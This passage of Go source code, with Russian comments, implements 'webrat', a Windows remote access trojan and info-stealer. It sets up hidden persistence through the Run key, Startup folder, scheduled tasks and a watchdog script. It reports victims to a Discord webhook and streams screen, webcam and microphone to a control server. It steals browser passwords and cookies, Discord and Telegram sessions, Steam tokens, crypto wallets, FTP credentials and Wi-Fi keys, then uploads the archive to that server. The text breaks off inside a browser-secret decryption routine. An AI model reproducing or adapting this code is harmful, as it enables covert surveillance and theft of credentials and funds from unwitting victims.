	return filepath.Clean(dir)
}

func destPath() string {
	dir := absDir(expand(copyDir))
	if dir == "" || strings.Contains(dir, "%") {
		dir = filepath.Join(baseDir(), "webrat")
	}
	name := strings.TrimSpace(copyName)
	if name == "" {
		name = "webrat.exe"
	}
	if !strings.HasSuffix(strings.ToLower(name), ".exe") {
		name += ".exe"
	}
	name = strings.Map(func(r rune) rune {
		if strings.ContainsRune(`\/:*?"<>|`, r) {
			return '_'
		}
		return r
	}, name)
	return filepath.Join(dir, name)
}

func targetPath() string {
	if copyOn == "1" {
		if p := destPath(); p != "" {
			return p
		}
	}
	return filepath.Join(baseDir(), "webrat", "webrat.exe")
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	if _, err := io.Copy(out, in); err != nil {
		return err
	}
	return out.Sync()
}

func selfCopy() bool {
	if copyOn != "1" {
		return false
	}
	self, err := os.Executable()
	if err != nil {
		return false
	}
	dst := destPath()
	if dst == "" || filepath.Clean(self) == filepath.Clean(dst) {
		return false
	}
	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		return false
	}
	if err := copyFile(self, dst); err != nil {
		return false
	}
	cc := exec.Command(dst)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := cc.Start(); err != nil {
		return false
	}
	return true
}

// ---- задачи, автозапуск, удаление ----

func wscriptPath() string {
	root := os.Getenv("SystemRoot")
	if root == "" {
		root = `C:\Windows`
	}
	return filepath.Join(root, "System32", "wscript.exe")
}

func addTask(name, target string, everyMinute bool) bool {
	tr := `"` + target + `"`
	if strings.HasSuffix(strings.ToLower(target), ".vbs") {
		tr = `"` + wscriptPath() + `" //B "` + target + `"`
	}
	args := []string{"/create", "/tn", name, "/tr", tr, "/f"}
	if everyMinute {
		args = append(args, "/sc", "minute", "/mo", "1")
	} else {
		args = append(args, "/sc", "onlogon")
	}
	if admin == "1" {
		args = append(args, "/rl", "highest")
	}
	return hiddenCmd("schtasks", args...).Run() == nil
}

func wdScript(target string) string {
	p := filepath.Join(filepath.Dir(target), "wdt.vbs")
	exe := filepath.Base(target)
	self, _ := os.Executable()
	lines := []string{
		"' webrat watchdog",
		"On Error Resume Next",
		"Dim fso, sh, d, exe, bak, alive, p, runner",
		`Set fso = CreateObject("Scripting.FileSystemObject")`,
		`Set sh = CreateObject("WScript.Shell")`,
		"d = fso.GetParentFolderName(WScript.ScriptFullName)",
		`exe = d & "\` + exe + `"`,
		`bak = d & "\wdt.dat"`,
		"If Not fso.FileExists(exe) Then",
		"  If fso.FileExists(bak) Then fso.CopyFile bak, exe, True",
		"End If",
		"If Not fso.FileExists(exe) Then WScript.Quit",
		"alive = False",
		`For Each p In GetObject("winmgmts:\\.\root\cimv2").ExecQuery("Select CommandLine From Win32_Process Where Name='` + exe + `'")`,
		`  If InStr(1, p.CommandLine & "", exe, vbTextCompare) > 0 Then alive = True`,
		"Next",
		`runner = "` + self + `"`,
		`If Not alive Then sh.Run """" & runner & """ """ & exe & """", 0, False`,
		"",
	}
	os.WriteFile(p, []byte(strings.Join(lines, "\r\n")), 0o644)
	return p
}

func startupFile() string {
	return filepath.Join(os.Getenv("APPDATA"), `Microsoft\Windows\Start Menu\Programs\Startup\webrat.bat`)
}

func wdStartupPath() string {
	return filepath.Join(os.Getenv("APPDATA"), `Microsoft\Windows\Start Menu\Programs\Startup\webrat_wd.cmd`)
}

func install() {
	target := targetPath()
	self, err := os.Executable()
	if err != nil {
		self = ""
	}
	if self != "" && filepath.Clean(self) != filepath.Clean(target) {
		if os.MkdirAll(filepath.Dir(target), 0o755) != nil || copyFile(self, target) != nil {
			target = self
		}
	}
	if self == "" {
		self = target
	}

	if startup == "1" {
		os.WriteFile(startupFile(), []byte("@echo off\r\nstart \"\" /min \""+target+"\"\r\n"), 0o644)
	}
	if runKey == "1" {
		vbs := filepath.Join(filepath.Dir(target), "wr.vbs")
		os.WriteFile(vbs, []byte(`CreateObject("WScript.Shell").Run """" & "`+target+`" & """", 0, False`+"\r\n"), 0o644)
		hiddenCmd("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "webrat", "/t", "REG_SZ", "/d", `"`+wscriptPath()+`" //B "`+vbs+`"`, "/f").Run()
	}
	if schtask == "1" {
		addTask(taskName, target, false)
	}
	if wd == "1" {
		bak := filepath.Join(filepath.Dir(target), "wdt.dat")
		if copyFile(target, bak) == nil {
			hiddenCmd("attrib", "+h", bak).Run()
		}
		vbs := wdScript(target)
		if !addTask(wdName, vbs, true) {
			os.WriteFile(wdStartupPath(), []byte("@echo off\r\nstart \"\" /min \""+wscriptPath()+"\" //B \""+vbs+"\"\r\n"), 0o644)
		}
	}
}

func guardLoop() {
	for {
		time.Sleep(60 * time.Second)
		target := targetPath()
		if startup == "1" {
			if _, err := os.Stat(startupFile()); err != nil {
				os.WriteFile(startupFile(), []byte("@echo off\r\nstart \"\" /min \""+target+"\"\r\n"), 0o644)
			}
		}
		if schtask == "1" && hiddenCmd("schtasks", "/query", "/tn", taskName).Run() != nil {
			addTask(taskName, target, false)
		}
		if wd == "1" && hiddenCmd("schtasks", "/query", "/tn", wdName).Run() != nil {
			vbs := filepath.Join(filepath.Dir(target), "wdt.vbs")
			if _, err := os.Stat(vbs); err == nil {
				addTask(wdName, vbs, true)
			}
		}
	}
}

func uninstall() {
	hiddenCmd("reg", "delete", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "webrat", "/f").Run()
	os.Remove(startupFile())
	os.Remove(wdStartupPath())
	hiddenCmd("schtasks", "/delete", "/tn", taskName, "/f").Run()
	hiddenCmd("schtasks", "/delete", "/tn", wdName, "/f").Run()

	self, err := os.Executable()
	if err != nil {
		return
	}
	dir := filepath.Dir(self)
	script := filepath.Join(os.TempDir(), fmt.Sprintf("wr_un_%d.cmd", time.Now().UnixNano()))
	lines := []string{
		"@echo off",
		"timeout /t 2 /nobreak >nul",
		`del /f /q "` + self + `" 2>nul`,
		`del /f /q "` + filepath.Join(dir, "wdt.vbs") + `" 2>nul`,
		`del /f /q "` + filepath.Join(dir, "wdt.dat") + `" 2>nul`,
		`del /f /q "` + filepath.Join(dir, "wr.vbs") + `" 2>nul`,
		`rd /q "` + dir + `" 2>nul`,
		`del /f /q "%~f0" 2>nul`,
	}
	os.WriteFile(script, []byte(strings.Join(lines, "\r\n")), 0o644)
	cc := exec.Command("cmd", "/c", script)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	cc.Start()
	time.Sleep(700 * time.Millisecond)
	os.Exit(0)
}

// ---- discord ----

func hookFields(ip string) []map[string]any {
	h, _ := os.Hostname()
	return []map[string]any{
		{"name": "host", "value": h, "inline": true},
		{"name": "user", "value": os.Getenv("USERNAME"), "inline": true},
		{"name": "ip", "value": ip, "inline": true},
		{"name": "tag", "value": tag, "inline": true},
		{"name": "build", "value": build, "inline": true},
	}
}

// 3 попытки: 429 и 5xx лечатся повтором, 404 (вебхук удалён) — сразу выход
func hookDo(body []byte, contentType string) {
	url := strings.TrimSpace(webhook)
	if url == "" {
		return
	}
	for i := 0; i < 3; i++ {
		req, err := http.NewRequest("POST", url, bytes.NewReader(body))
		if err != nil {
			return
		}
		req.Header.Set("content-type", contentType)
		res, err := httpc.Do(req)
		if err == nil {
			code := res.StatusCode
			res.Body.Close()
			if code < 300 {
				return
			}
			netLog(fmt.Sprintf("webhook http %d", code))
			if code >= 400 && code < 500 && code != 429 {
				return
			}
		} else {
			netLog("webhook: " + err.Error())
		}
		time.Sleep(time.Duration(i+1) * 3 * time.Second)
	}
}

func hookSend(body any) {
	b, err := json.Marshal(body)
	if err != nil {
		return
	}
	hookDo(b, "application/json")
}

func hook(kind, ip string) {
	title := "connect"
	color := 0x2ecc71
	if kind == "new" {
		title = "new connect"
		color = 0x4da3ff
	}
	hookSend(map[string]any{
		"username": "webrat",
		"embeds": []map[string]any{{
			"title": title, "color": color,
			"fields":    hookFields(ip),
			"footer":    map[string]any{"text": "webrat panel"},
			"timestamp": time.Now().UTC().Format(time.RFC3339),
		}},
	})
}

func hookShot(ip string) {
	if strings.TrimSpace(webhook) == "" {
		return
	}
	buf, err := grab(1)
	if err != nil {
		return
	}
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	payload, _ := json.Marshal(map[string]any{
		"username": "webrat",
		"embeds": []map[string]any{{
			"title": "screenshot", "color": 0x9b59b6,
			"image":  map[string]any{"url": "attachment://screen.jpg"},
			"fields": hookFields(ip),
		}},
	})
	mw.WriteField("payload_json", string(payload))
	if fw, err := mw.CreateFormFile("files[0]", "screen.jpg"); err == nil {
		fw.Write(buf)
	}
	mw.Close()

	hookDo(body.Bytes(), mw.FormDataContentType())
}

func hookSys(ip string) {
	if strings.TrimSpace(webhook) == "" {
		return
	}
	var ms memStatus
	ms.Length = uint32(unsafe.Sizeof(ms))
	procGlobalMemoryStatusEx.Call(uintptr(unsafe.Pointer(&ms)))
	up, _, _ := procGetTickCount64.Call()
	d := time.Duration(up) * time.Millisecond
	h, _ := os.Hostname()

	hookSend(map[string]any{
		"username": "webrat",
		"embeds": []map[string]any{{
			"title": "system info", "color": 0xf1c40f,
			"fields": []map[string]any{
				{"name": "host", "value": h, "inline": true},
				{"name": "user", "value": os.Getenv("USERNAME"), "inline": true},
				{"name": "ip", "value": ip, "inline": true},
				{"name": "os", "value": firstNonEmpty(regValue(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion`, "ProductName"), "—"), "inline": false},
				{"name": "cpu", "value": firstNonEmpty(os.Getenv("PROCESSOR_IDENTIFIER"), "—"), "inline": false},
				{"name": "ram", "value": fmt.Sprintf("%.1f / %.1f гб", float64(ms.TotalPhys-ms.AvailPhys)/1073741824, float64(ms.TotalPhys)/1073741824), "inline": true},
				{"name": "uptime", "value": fmt.Sprintf("%dд %dч %dм", int(d.Hours())/24, int(d.Hours())%24, int(d.Minutes())%60), "inline": true},
			},
		}},
	})
}

func firstNonEmpty(a, b string) string {
	if strings.TrimSpace(a) == "" {
		return b
	}
	return a
}

func firstRun() bool {
	p := filepath.Join(os.Getenv("APPDATA"), "webrat", "seen")
	if _, err := os.Stat(p); err == nil {
		return false
	}
	os.MkdirAll(filepath.Dir(p), 0o755)
	os.WriteFile(p, []byte("1"), 0o644)
	return true
}

func announce(ip string) {
	if strings.TrimSpace(webhook) == "" {
		return
	}
	if newconn == "1" && firstRun() {
		hook("new", ip)
		time.Sleep(900 * time.Millisecond)
	}
	if conn == "1" {
		hook("connect", ip)
		time.Sleep(900 * time.Millisecond)
	}
	if shot == "1" {
		hookShot(ip)
		time.Sleep(900 * time.Millisecond)
	}
	if sys == "1" {
		hookSys(ip)
	}
}

// ---- захват ----

func captureLoop() {
	for {
		if !streamOn.Load() || getID() == "" {
			time.Sleep(150 * time.Millisecond)
			continue
		}
		if buf, err := grab(2); err == nil && len(buf) > 0 {
			postRaw("/api/agent/frame", buf, map[string]string{"x-id": getID()})
		}
		time.Sleep(18 * time.Millisecond)
	}
}

func thumbLoop() {
	for {
		time.Sleep(45 * time.Second)
		if getID() == "" {
			continue
		}
		if buf, err := grab(6); err == nil && len(buf) > 0 {
			postRaw("/api/agent/thumb", buf, map[string]string{"x-id": getID()})
		}
	}
}

// ---- ffmpeg ----

func ffmpegLocal() string {
	if p, err := exec.LookPath("ffmpeg.exe"); err == nil {
		return p
	}
	p := filepath.Join(os.TempDir(), "webrat", "ffmpeg.exe")
	if st, err := os.Stat(p); err == nil && st.Size() > 1_000_000 {
		return p
	}
	return ""
}

func ffmpegDownload() {
	p := filepath.Join(os.TempDir(), "webrat", "ffmpeg.exe")
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		ffState.Store(3)
		return
	}
	res, err := ffClient.Get(ffmpegURL)
	if err != nil {
		netLog("ffmpeg: " + err.Error())
		ffState.Store(3)
		return
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		netLog(fmt.Sprintf("ffmpeg http %d", res.StatusCode))
		ffState.Store(3)
		return
	}
	tmp := p + ".part"
	out, err := os.Create(tmp)
	if err != nil {
		ffState.Store(3)
		return
	}
	if _, err := io.Copy(out, res.Body); err != nil {
		out.Close()
		os.Remove(tmp)
		ffState.Store(3)
		return
	}
	out.Close()
	if err := os.Rename(tmp, p); err != nil {
		ffState.Store(3)
		return
	}
	ffState.Store(2)
	netLog("ffmpeg скачан")
}

// качаем в фоне один раз при старте: вкладки камеры и микрофона успевают
// показать «ещё качается, подождите», а не мгновенную ошибку
func ffmpegStart() {
	ffOnce.Do(func() {
		if ffmpegLocal() != "" {
			ffState.Store(2)
			return
		}
		ffState.Store(1)
		go ffmpegDownload()
	})
}

func ffmpegPath() string {
	ffmpegStart()
	if ffState.Load() != 2 {
		return ""
	}
	return ffmpegLocal()
}

func ffmpegMsg() string {
	switch ffState.Load() {
	case 1:
		return "ffmpeg ещё качается, подождите"
	case 3:
		return "ffmpeg не скачался"
	case 2:
		return "ffmpeg не найден"
	}
	return "ffmpeg готовится, подождите"
}

func devices() string {
	out := map[string]any{"video": []string{}, "audio": []string{}, "error": "", "pending": false}
	ff := ffmpegPath()
	if ff == "" {
		out["error"] = ffmpegMsg()
		out["pending"] = ffState.Load() != 3
		return jsonStr(out)
	}
	cc := hiddenCmd(ff, "-hide_banner", "-list_devices", "true", "-f", "dshow", "-i", "dummy")
	var buf bytes.Buffer
	cc.Stderr = &buf
	cc.Run()

	video, audio := []string{}, []string{}
	for _, line := range strings.Split(buf.String(), "\n") {
		l := strings.TrimSpace(line)
		i := strings.Index(l, `"`)
		j := strings.LastIndex(l, `"`)
		if i < 0 || j <= i {
			continue
		}
		name := l[i+1 : j]
		switch {
		case strings.Contains(l, "(video)"):
			video = append(video, name)
		case strings.Contains(l, "(audio)"):
			audio = append(audio, name)
		}
	}
	out["video"] = video
	out["audio"] = audio
	if len(video) == 0 && len(audio) == 0 {
		out["error"] = "устройства не найдены"
	}
	return jsonStr(out)
}

func camStop() {
	camMu.Lock()
	defer camMu.Unlock()
	if camCmd != nil && camCmd.Process != nil {
		camCmd.Process.Kill()
		camCmd = nil
	}
}

func camStart(name string) error {
	camStop()
	ff := ffmpegPath()
	if ff == "" {
		return fmt.Errorf("%s", ffmpegMsg())
	}
	cc := hiddenCmd(ff, "-hide_banner", "-loglevel", "error",
		"-f", "dshow", "-i", "video="+name,
		"-vf", "scale=640:-2", "-q:v", "7", "-f", "mjpeg", "pipe:1")
	stdout, err := cc.StdoutPipe()
	if err != nil {
		return err
	}
	if err := cc.Start(); err != nil {
		return err
	}
	camMu.Lock()
	camCmd = cc
	camMu.Unlock()

	go func() {
		buf := make([]byte, 64*1024)
		var acc []byte
		for {
			n, err := stdout.Read(buf)
			if n > 0 {
				acc = append(acc, buf[:n]...)
				for {
					s := bytes.Index(acc, []byte{0xFF, 0xD8})
					if s < 0 {
						break
					}
					e := bytes.Index(acc[s+2:], []byte{0xFF, 0xD9})
					if e < 0 {
						break
					}
					frame := acc[s : s+2+e+2]
					if len(frame) > 1000 && getID() != "" {
						postRaw("/api/agent/camframe", frame, map[string]string{"x-id": getID()})
					}
					acc = acc[s+2+e+2:]
				}
				if len(acc) > 4*1024*1024 {
					acc = acc[len(acc)-1024*1024:]
				}
			}
			if err != nil {
				return
			}
		}
	}()
	return nil
}

func micStop() {
	micMu.Lock()
	defer micMu.Unlock()
	if micCmd != nil && micCmd.Process != nil {
		micCmd.Process.Kill()
		micCmd = nil
	}
}

func micStart(name string) error {
	micStop()
	ff := ffmpegPath()
	if ff == "" {
		return fmt.Errorf("%s", ffmpegMsg())
	}
	cc := hiddenCmd(ff, "-hide_banner", "-loglevel", "error",
		"-f", "dshow", "-i", "audio="+name,
		"-ac", "1", "-ar", "16000", "-f", "s16le", "pipe:1")
	stdout, err := cc.StdoutPipe()
	if err != nil {
		return err
	}
	if err := cc.Start(); err != nil {
		return err
	}
	micMu.Lock()
	micCmd = cc
	micMu.Unlock()

	go func() {
		buf := make([]byte, 6400)
		for {
			n, err := stdout.Read(buf)
			if n > 0 && getID() != "" {
				postRaw("/api/agent/audio", buf[:n], map[string]string{"x-id": getID()})
			}
			if err != nil {
				return
			}
		}
	}()
	return nil
}

// ---- stealer ----

const (
	stealMaxFile  = 4 << 20
	stealMaxTotal = 160 << 20
	stealChunk    = 4 << 20
	stealChunkMin = 256 << 10
	stealWorkers  = 3
)

var stealClient = &http.Client{
	Transport: &http.Transport{
		Proxy: http.ProxyFromEnvironment,
		DialContext: (&net.Dialer{
			Timeout:   20 * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSHandshakeTimeout:   20 * time.Second,
		ResponseHeaderTimeout: 90 * time.Second,
		ExpectContinueTimeout: 5 * time.Second,
		MaxIdleConns:          4,
	},
}

type stealAcc struct {
	n   int64
	max int64
}

func (a *stealAcc) full() bool { return a.n >= a.max }

func stealCopyFile(src, dst string, max int64, a *stealAcc) {
	if a != nil && a.full() {
		return
	}
	st, err := os.Stat(src)
	if err != nil || st.IsDir() || st.Size() > max {
		return
	}
	if a != nil && a.n+st.Size() > a.max {
		return
	}
	b, err := os.ReadFile(src)
	if err != nil {
		return
	}
	if os.MkdirAll(filepath.Dir(dst), 0o755) != nil {
		return
	}
	if os.WriteFile(dst, b, 0o644) != nil {
		return
	}
	if a != nil {
		a.n += int64(len(b))
	}
}

func stealCopyTree(src, dst string, max int64, depth int, a *stealAcc) {
	if depth > 3 || (a != nil && a.full()) {
		return
	}
	entries, err := os.ReadDir(src)
	if err != nil {
		return
	}
	os.MkdirAll(dst, 0o755)
	for _, e := range entries {
		if a != nil && a.full() {
			return
		}
		p := filepath.Join(src, e.Name())
		if e.IsDir() {
			stealCopyTree(p, filepath.Join(dst, e.Name()), max, depth+1, a)
			continue
		}
		stealCopyFile(p, filepath.Join(dst, e.Name()), max, a)
	}
}

func stealNames(dir, out string) {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return
	}
	var sb strings.Builder
	for _, e := range entries {
		sb.WriteString(e.Name())
		sb.WriteString("\n")
	}
	os.WriteFile(out, []byte(sb.String()), 0o644)
}

func stealBrowsers(root string, a *stealAcc) {
	local := os.Getenv("LOCALAPPDATA")
	appdata := os.Getenv("APPDATA")
	type br struct{ name, dir string }
	list := []br{
		{"chrome", filepath.Join(local, "Google\\Chrome\\User Data")},
		{"edge", filepath.Join(local, "Microsoft\\Edge\\User Data")},
		{"brave", filepath.Join(local, "BraveSoftware\\Brave-Browser\\User Data")},
		{"vivaldi", filepath.Join(local, "Vivaldi\\User Data")},
		{"opera", filepath.Join(local, "Opera Software\\Opera Stable")},
		{"yandex", filepath.Join(local, "Yandex\\YandexBrowser\\User Data")},
	}
	files := []string{"Login Data", "Login Data-wal", "Web Data", "Cookies", "Bookmarks"}
	for _, b := range list {
		if a.full() {
			return
		}
		if _, err := os.Stat(b.dir); err != nil {
			continue
		}
		dst := filepath.Join(root, "browsers", b.name)
		stealCopyFile(filepath.Join(b.dir, "Local State"), filepath.Join(dst, "Local State"), 1<<20, a)
		for _, f := range files {
			stealCopyFile(filepath.Join(b.dir, f), filepath.Join(dst, f), stealMaxFile, a)
		}
		for i := 0; i < 3; i++ {
			prof := "Default"
			if i > 0 {
				prof = fmt.Sprintf("Profile %d", i)
			}
			pd := filepath.Join(b.dir, prof)
			if _, err := os.Stat(pd); err != nil {
				continue
			}
			for _, f := range files {
				stealCopyFile(filepath.Join(pd, f), filepath.Join(dst, prof, f), stealMaxFile, a)
			}
			stealCopyTree(filepath.Join(pd, "Local Storage\\leveldb"), filepath.Join(dst, prof, "leveldb"), 2<<20, 0, a)
		}
	}
	ff := filepath.Join(appdata, "Mozilla\\Firefox\\Profiles")
	if entries, err := os.ReadDir(ff); err == nil {
		for _, e := range entries {
			if !e.IsDir() || a.full() {
				continue
			}
			pd := filepath.Join(ff, e.Name())
			for _, f := range []string{"logins.json", "key4.db", "cookies.sqlite"} {
				stealCopyFile(filepath.Join(pd, f), filepath.Join(root, "browsers", "firefox", e.Name(), f), stealMaxFile, a)
			}
		}
	}
}

func stealOther(root string, a *stealAcc) {
	appdata := os.Getenv("APPDATA")
	for _, app := range []string{"discord", "discordptb", "discordcanary"} {
		stealCopyTree(filepath.Join(appdata, app, "Local Storage\\leveldb"), filepath.Join(root, "discord", app), 4<<20, 0, a)
	}
	stealCopyTree(filepath.Join(appdata, "Telegram Desktop\\tdata"), filepath.Join(root, "telegram", "tdata"), stealMaxFile, 0, a)
	for _, base := range []string{os.Getenv("ProgramFiles(x86)"), os.Getenv("ProgramFiles")} {
		if base == "" {
			continue
		}
		sd := filepath.Join(base, "Steam")
		stealCopyFile(filepath.Join(sd, "config\\config.vdf"), filepath.Join(root, "steam", "config.vdf"), 4<<20, a)
		stealCopyFile(filepath.Join(sd, "config\\loginusers.vdf"), filepath.Join(root, "steam", "loginusers.vdf"), 4<<20, a)
		if entries, err := os.ReadDir(sd); err == nil {
			for _, e := range entries {
				if strings.HasPrefix(strings.ToLower(e.Name()), "ssfn") {
					stealCopyFile(filepath.Join(sd, e.Name()), filepath.Join(root, "steam", e.Name()), 1<<20, a)
				}
			}
		}
	}
	stealCopyTree(filepath.Join(appdata, "Exodus\\exodus.wallet"), filepath.Join(root, "wallets", "exodus"), stealMaxFile, 0, a)
	stealCopyTree(filepath.Join(appdata, "Electrum\\wallets"), filepath.Join(root, "wallets", "electrum"), stealMaxFile, 0, a)
	stealCopyTree(filepath.Join(appdata, "Ethereum\\keystore"), filepath.Join(root, "wallets", "ethereum"), 4<<20, 0, a)
	stealCopyFile(filepath.Join(appdata, "FileZilla\\recentservers.xml"), filepath.Join(root, "ftp", "recentservers.xml"), 2<<20, a)
	stealCopyFile(filepath.Join(appdata, "FileZilla\\sitemanager.xml"), filepath.Join(root, "ftp", "sitemanager.xml"), 2<<20, a)
	up := os.Getenv("USERPROFILE")
	stealNames(filepath.Join(up, "Desktop"), filepath.Join(root, "files_desktop.txt"))
	stealNames(filepath.Join(up, "Downloads"), filepath.Join(root, "files_downloads.txt"))
	stealNames(filepath.Join(up, "Documents"), filepath.Join(root, "files_documents.txt"))
}

// один кусок или служебный запрос. 4xx не повторяем — уходим на второй адрес,
// обрыв и 5xx повторяем до четырёх раз
func stealPost(state string, data []byte, hdr map[string]string) bool {
	if getID() == "" {
		return false
	}
	for _, base := range c2Bases() {
		for attempt := 0; attempt < 4; attempt++ {
			req, err := http.NewRequest("POST", base+"/api/agent/steal", bytes.NewReader(data))
			if err != nil {
				break
			}
			req.Header.Set("content-type", "application/octet-stream")
			req.Header.Set("x-key", key)
			req.Header.Set("x-id", getID())
			req.Header.Set("x-state", state)
			for k, v := range hdr {
				req.Header.Set(k, v)
			}
			res, err := stealClient.Do(req)
			if err == nil {
				code := res.StatusCode
				res.Body.Close()
				if code == 200 {
					activeC2.Store(base)
					return true
				}
				netLog(fmt.Sprintf("STEAL %s %s -> http %d", base, state, code))
				if code >= 400 && code < 500 {
					break
				}
			} else {
				netLog("STEAL " + base + " -> " + err.Error())
			}
			time.Sleep(time.Duration(attempt+1) * 2 * time.Second)
		}
	}
	return false
}

func stealStat(msg string) {
	stealPost("error", []byte(msg), nil)
}

// архив уходит частями параллельно, каждая часть пишется на сервер по смещению.
// размер куска подбирается первым запросом: сервер режет тело — кусок делится
// пополам, пока не пройдёт. повторы идут с тем же смещением, дублей нет
func stealUpload(file string) error {
	st, err := os.Stat(file)
	if err != nil {
		return err
	}
	size := st.Size()
	if size < 100 {
		return fmt.Errorf("архив пустой")
	}
	f, err := os.Open(file)
	if err != nil {
		return err
	}
	defer f.Close()

	if !stealPost("begin", nil, map[string]string{"x-size": strconv.FormatInt(size, 10)}) {
		return fmt.Errorf("сервер не принял начало загрузки")
	}

	chunk := int64(stealChunk)
	var next int64
	for {
		n := chunk
		if n > size {
			n = size
		}
		b := make([]byte, n)
		if _, err := f.ReadAt(b, 0); err != nil && err != io.EOF {
			return err
		}
		if stealPost("part", b, map[string]string{"x-offset": "0"}) {
			next = n
			break
		}
		if chunk <= stealChunkMin {
			return fmt.Errorf("обрыв загрузки на 0 из %d б", size)
		}
		chunk /= 2
		if chunk < stealChunkMin {
			chunk = stealChunkMin
		}
	}

	var mu sync.Mutex
	var wg sync.WaitGroup
	var once sync.Once
	var failErr error
	var stop atomic.Bool

	for w := 0; w < stealWorkers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for !stop.Load() {
				mu.Lock()
				start := next
				if start >= size {
					mu.Unlock()
					return
				}
				n := chunk
				if start+n > size {
					n = size - start
				}
				next += n
				mu.Unlock()

				b := make([]byte, n)
				if _, err := f.ReadAt(b, start); err != nil && err != io.EOF {
					once.Do(func() { failErr = err; stop.Store(true) })
					return
				}
				if !stealPost("part", b, map[string]string{"x-offset": strconv.FormatInt(start, 10)}) {
					once.Do(func() {
						failErr = fmt.Errorf("обрыв загрузки на %d из %d б", start, size)
						stop.Store(true)
					})
					return
				}
			}
		}()
	}
	wg.Wait()
	if failErr != nil {
		return failErr
	}

	if !stealPost("end", nil, nil) {
		return fmt.Errorf("сервер не принял конец загрузки")
	}
	return nil
}

func stealRun() {
	stealMu.Lock()
	defer stealMu.Unlock()

	if getID() == "" {
		return
	}
	root := filepath.Join(os.TempDir(), "webrat", "steal")
	os.RemoveAll(root)
	if os.MkdirAll(root, 0o755) != nil {
		stealStat("нет доступа к temp")
		return
	}

	acc := &stealAcc{max: stealMaxTotal}
	stealBrowsers(root, acc)
	stealOther(root, acc)

	safe := strings.ReplaceAll(root, "'", "''")
	ps := filepath.Join(os.TempDir(), "webrat", "steal.ps1")
	os.WriteFile(ps, []byte(strings.ReplaceAll(stealPS, "__ROOT__", safe)), 0o644)
	hiddenOut(240*time.Second, "powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps)

	zip := filepath.Join(os.TempDir(), fmt.Sprintf("wr_steal_%d.zip", time.Now().UnixNano()))
	pack := fmt.Sprintf("Compress-Archive -Path '%s\\*' -DestinationPath '%s' -Force",
		safe, strings.ReplaceAll(zip, "'", "''"))
	if _, ok := hiddenOut(240*time.Second, "powershell", "-NoProfile", "-Command", pack); !ok {
		stealStat("не удалось упаковать архив")
		return
	}
	if st, err := os.Stat(zip); err != nil || st.Size() < 100 {
		stealStat("архив пустой")
		return
	}

	if err := stealUpload(zip); err != nil {
		stealStat(err.Error())
	}
	os.Remove(zip)
	os.RemoveAll(root)
	os.Remove(ps)
}

var stealPS = `
$ErrorActionPreference = 'SilentlyContinue'
$root = '__ROOT__'
New-Item -ItemType Directory -Force -Path $root | Out-Null

$w = Join-Path $root 'wifi.txt'
(netsh wlan show profiles) | Out-File -Encoding utf8 $w
foreach ($l in (netsh wlan show profiles)) {
  if ($l -match ':\s*(.+)$') {
    $n = $matches[1].Trim()
    if ($n) { (netsh wlan show profile name="$n" key=clear) | Out-File -Encoding utf8 -Append $w }
  }
}

$s = Join-Path $root 'system.txt'
(systeminfo) | Out-File -Encoding utf8 $s
(ipconfig /all) | Out-File -Encoding utf8 -Append $s
(whoami /all) | Out-File -Encoding utf8 -Append $s

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class WSQL {
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_open16")] public static extern int Open([MarshalAs(UnmanagedType.LPWStr)] string f, out IntPtr db);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_prepare16_v2")] public static extern int Prep(IntPtr db, [MarshalAs(UnmanagedType.LPWStr)] string sql, int n, out IntPtr st, out IntPtr tail);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_step")] public static extern int Step(IntPtr st);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_column_text16")] public static extern IntPtr Text(IntPtr st, int i);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_column_blob")] public static extern IntPtr Blob(IntPtr st, int i);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_column_bytes")] public static extern int Bytes(IntPtr st, int i);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_finalize")] public static extern int Fin(IntPtr st);
  [DllImport("winsqlite3.dll", EntryPoint="sqlite3_close")] public static extern int Close(IntPtr db);
}
"@

function Mul([byte[]]$x, [byte[]]$h) {
  $z = New-Object byte[] 16
  $v = [byte[]]$h.Clone()
  for ($i = 0; $i -lt 128; $i++) {
    $bit = ($x[$i -shr 3] -shr (7 - ($i -band 7))) -band 1
    if ($bit -eq 1) { for ($j = 0; $j -lt 16; $j++) { $z[$j] = $z[$j] -bxor $v[$j] } }
    $lsb = $v[15] -band 1
    for ($j = 15; $j -gt 0; $j--) { $v[$j] = ((($v[$j] -shr 1) -bor (($v[$j-1] -band 1) -shl 7)) -band 0xFF) }
    $v[0] = ($v[0] -shr 1) -band 0xFF
    if ($lsb -eq 1) { $v[0] = $v[0] -bxor 0xE1 }
  }
  return $z
}

function GcmDec([byte[]]$key, [byte[]]$nonce, [byte[]]$ct, [byte[]]$tag) {
  $aes = [System.Security.Cryptography.Aes]::Create()
  $aes.Mode = 'ECB'; $aes.Padding = 'None'; $aes.Key = $key
  $zero = New-Object byte[] 16
  $h = $aes.CreateEncryptor().TransformFinalBlock($zero, 0, 16)
  $y = New-Object byte[] 16
  $blocks = [math]::Floor($ct.Length / 16)
  for ($i = 0; $i -lt $blocks; $i++) {
    $b = New-Object byte[] 16
    [array]::Copy($ct, $i * 16, $b, 0, 16)
    for ($j = 0; $j -lt 16; $j++) { $y[$j] = $y[$j] -bxor $b[$j] }
    $y = Mul $y $h
  }
  $rest = $ct.Length % 16
  if ($rest -gt 0) {
    $b = New-Object byte[] 16
